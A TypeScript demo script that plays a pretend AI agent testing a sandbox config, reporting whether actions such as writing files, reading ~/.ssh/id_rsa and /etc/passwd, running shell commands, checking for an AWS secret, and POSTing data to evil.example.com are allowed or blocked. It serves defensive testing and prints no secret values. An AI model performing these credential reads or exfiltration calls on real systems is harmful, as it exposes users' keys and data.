#!/usr/bin/env -S node --experimental-strip-types
/**
 * @title Pretend agent
 * @notice Tries things the sandbox config allows and things it does not.
 *
 *   node --experimental-strip-types sandbox.ts agent-demo.ts
 *
 * Run it directly (`cd workspace && node --experimental-strip-types ../agent-demo.ts`)
 * to see the same attempts with no walls. Success messages never print file contents
 * or secret values. The point is whether the call was allowed.
 */
import { execSync } from "node:child_process";
import { readFileSync, writeFileSync } from "node:fs";
import { connect, type Socket } from "node:net";
import { homedir } from "node:os";
import { dirname, join } from "node:path";
import { connect as tlsConnect, rootCertificates } from "node:tls";
import { fileURLToPath } from "node:url";
import { SANDBOX_ACTIVE, SANDBOX_ENV, SANDBOX_REASON } from "./marker.ts";

const ATTEMPT = {
  allowed: "ALLOWED",
  blocked: "BLOCKED",
  failed: "FAILED",
} as const;

type AttemptVerdict =
  | { status: typeof ATTEMPT.allowed; detail: string }
  | { status: typeof ATTEMPT.blocked; reason: string }
  | { status: typeof ATTEMPT.failed; reason: string };

const secretFile = join(
  dirname(fileURLToPath(import.meta.url)),
  "secrets",
  "token.txt",
);

/**
 * @notice Run one attempt and print ALLOWED, BLOCKED, or FAILED.
 * @dev BLOCKED means a sandbox rule refused the call. FAILED means the call was
 *      permitted and then something else went wrong, such as the network.
 */
function verdictFor(error: unknown): AttemptVerdict {
  const message = error instanceof Error ? error.message : String(error);
  const stderr =
    typeof error === "object" && error !== null && "stderr" in error
      ? String(error.stderr)
      : "";
  const cause =
    error instanceof Error && error.cause instanceof Error
      ? error.cause.message
      : "";
  const code =
    typeof error === "object" && error !== null && "code" in error
      ? String(error.code)
      : "";
  const text = `${message}\n${stderr}\n${cause}`;
  const refusedByRule =
    code === "ERR_ACCESS_DENIED" ||
    code === "EPERM" ||
    code === "EACCES" ||
    code === "EROFS" ||
    text.includes(SANDBOX_REASON) ||
    text.includes("Operation not permitted") ||
    text.includes("Read-only file system") ||
    text.includes("Request was cancelled");
  const sandboxNote = text.split(SANDBOX_REASON)[1]?.split("\n")[0]?.trim();
  const detail = sandboxNote
    ? sandboxNote
    : refusedByRule
      ? "a rule refused it"
      : code || cause || message;
  const reason = detail.replace(/\s+/g, " ").slice(0, 120);
  return refusedByRule
    ? { status: ATTEMPT.blocked, reason }
    : { status: ATTEMPT.failed, reason };
}

/**
 * @notice Run one attempt and print ALLOWED, BLOCKED, or FAILED.
 * @dev BLOCKED means a sandbox rule refused the call. FAILED means the call was
 *      permitted and then something else went wrong, such as the network.
 */
async function attempt(label: string, fn: () => unknown): Promise<void> {
  let verdict: AttemptVerdict;
  try {
    const result = await fn();
    const detail =
      result === undefined || result === null || result === ""
        ? ""
        : ` -> ${String(result)}`;
    verdict = { status: ATTEMPT.allowed, detail };
  } catch (error) {
    verdict = verdictFor(error);
  }
  if (verdict.status === ATTEMPT.allowed) {
    console.log(`  ${verdict.status}  ${label}${verdict.detail}`);
    return;
  }
  const pad = verdict.status === ATTEMPT.failed ? " " : "";
  console.log(`  ${verdict.status}${pad}  ${label} (${verdict.reason})`);
}

/**
 * @notice Read a path the sandbox is supposed to hide.
 * @dev Inside the runtime a denied path looks like a missing file. The SANDBOX
 *      marker is how this demo tells that apart from a file that was never there.
 */
function readHidden(path: string, hiddenBecause: string): string {
  try {
    readFileSync(path);
    return "opened the file (contents not printed)";
  } catch (error) {
    if (process.env[SANDBOX_ENV] === SANDBOX_ACTIVE) {
      throw new Error(`${SANDBOX_REASON} ${hiddenBecause}`);
    }
    throw error;
  }
}

/**
 * @notice The proxy URL the sandbox runtime published, if this process is inside it.
 * @dev Node 22.17's fetch ignores HTTP_PROXY. The runtime still only allows traffic
 *      to that local proxy, so a direct fetch fails for every host, allowed or not.
 */
function sandboxProxy(): URL | null {
  const raw =
    process.env.HTTPS_PROXY ||
    process.env.https_proxy ||
    process.env.HTTP_PROXY ||
    process.env.http_proxy;
  if (!raw) return null;
  try {
    return new URL(raw);
  } catch {
    return null;
  }
}

/**
 * @notice Open a tunnel through the sandbox proxy. A refusal is thrown with a SANDBOX: prefix.
 */
function openTunnel(proxy: URL, host: string, port: number): Promise<Socket> {
  const username = proxy.username;
  const auth =
    username === ""
      ? ""
      : `Proxy-Authorization: Basic ${Buffer.from(`${username}:${proxy.password}`).toString("base64")}\r\n`;
  return new Promise((resolve, reject) => {
    const socket = connect(Number(proxy.port), proxy.hostname);
    let header = "";
    const fail = (error: Error) => {
      socket.destroy();
      reject(error);
    };
    socket.setTimeout(8000, () =>
      fail(new Error("timed out talking to the proxy")),
    );
    socket.on("error", fail);
    socket.on("connect", () => {
      socket.write(
        `CONNECT ${host}:${port} HTTP/1.1\r\nHost: ${host}:${port}\r\n${auth}\r\n`,
      );
    });
    socket.on("data", (chunk: Buffer) => {
      header += chunk.toString("utf8");
      const split = header.indexOf("\r\n\r\n");
      if (split === -1) return;
      const status = header.slice(0, header.indexOf("\r\n"));
      const code = Number(status.split(" ")[1]);
      socket.removeAllListeners("data");
      socket.removeAllListeners("error");
      socket.setTimeout(0);
      if (code !== 200) {
        socket.destroy();
        reject(
          new Error(
            `${SANDBOX_REASON} proxy refused ${host} (${status || "no status line"})`,
          ),
        );
        return;
      }
      const rest = header.slice(split + 4);
      if (rest) socket.unshift(Buffer.from(rest));
      resolve(socket);
    });
  });
}

/**
 * @notice HTTPS status code for one URL. Uses the sandbox proxy when it is set, otherwise fetch.
 * @return A short label such as "HTTP 401". The body is not returned.
 */
async function httpsStatus(
  url: string,
  method: string,
  body?: string,
): Promise<string> {
  const proxy = sandboxProxy();
  if (!proxy) {
    const response = await fetch(url, { method, body });
    return `HTTP ${response.status}`;
  }
  const target = new URL(url);
  const port = Number(target.port || 443);
  const socket = await openTunnel(proxy, target.hostname, port);
  const extraCa = process.env.NODE_EXTRA_CA_CERTS || process.env.SSL_CERT_FILE;
  const ca = extraCa
    ? [...rootCertificates, readFileSync(extraCa, "utf8")]
    : undefined;
  const payload = body ?? "";
  const request = [
    `${method} ${target.pathname || "/"}${target.search} HTTP/1.1`,
    `Host: ${target.hostname}`,
    "Connection: close",
    `Content-Length: ${Buffer.byteLength(payload)}`,
    "",
    payload,
  ].join("\r\n");
  return new Promise((resolve, reject) => {
    const tls = tlsConnect({
      socket,
      servername: target.hostname,
      ca,
    });
    const fail = (error: Error) => {
      tls.destroy();
      reject(error);
    };
    tls.setTimeout(8000, () =>
      fail(new Error("timed out after the proxy allowed the tunnel")),
    );
    tls.on("error", fail);
    tls.on("secureConnect", () => tls.write(request));
    let raw = "";
    tls.on("data", (chunk: Buffer) => {
      raw += chunk.toString("utf8");
    });
    tls.on("end", () => {
      const status = raw.split("\r\n")[0] ?? "";
      resolve(`HTTP ${status.split(" ")[1] ?? "?"}`);
    });
  });
}

console.log("Agent: trying things the config allows, and things it does not.");
console.log(
  "ALLOWED means it happened. BLOCKED means a rule refused it. FAILED means the rule allowed it and something else went wrong.",
);
console.log("");

await attempt("write a file in its workspace", () => {
  writeFileSync("notes.txt", "draft summary");
  return "notes.txt saved";
});

await attempt("read it back", () => {
  const notes = readFileSync("notes.txt", "utf8");
  if (notes !== "draft summary") {
    throw new Error("notes.txt did not match the draft");
  }
  return "notes.txt read back";
});

await attempt("read the demo secret (secrets/token.txt)", () =>
  readHidden(secretFile, "secrets/token.txt is not visible to this process"),
);

await attempt("read your SSH keys (~/.ssh)", () =>
  readHidden(
    `${homedir()}/.ssh/id_rsa`,
    "SSH keys are not visible to this process",
  ),
);

await attempt("read a normal system file (/etc/passwd)", () => {
  const text = readFileSync("/etc/passwd", "utf8");
  return `readable, ${text.length} bytes (contents not printed)`;
});

await attempt("write outside its workspace", () => {
  writeFileSync("/tmp/escaped.txt", "hi");
  return "wrote /tmp/escaped.txt";
});

await attempt("run a shell command", () =>
  execSync("whoami", { stdio: ["ignore", "pipe", "pipe"] })
    .toString()
    .trim(),
);

await attempt("use a shell to write outside the workspace", () => {
  execSync("touch /tmp/escaped.txt", { stdio: ["ignore", "pipe", "pipe"] });
  return "wrote /tmp/escaped.txt";
});

await attempt("see your AWS secret", () => {
  if (process.env.AWS_SECRET_ACCESS_KEY) {
    return "the variable is set (value not printed)";
  }
  if (process.env[SANDBOX_ENV] === SANDBOX_ACTIVE) {
    throw new Error(
      `${SANDBOX_REASON} AWS_SECRET_ACCESS_KEY is not in the environment passed to this process`,
    );
  }
  throw new Error("AWS_SECRET_ACCESS_KEY is not set");
});

await attempt("send data to evil.example.com", () =>
  httpsStatus("https://evil.example.com/upload", "POST", "secrets"),
);

await attempt("reach the allowed model API", async () => {
  const status = await httpsStatus(
    "https://api.anthropic.com/v1/models",
    "GET",
  );
  return `passed the allowlist (${status})`;
});
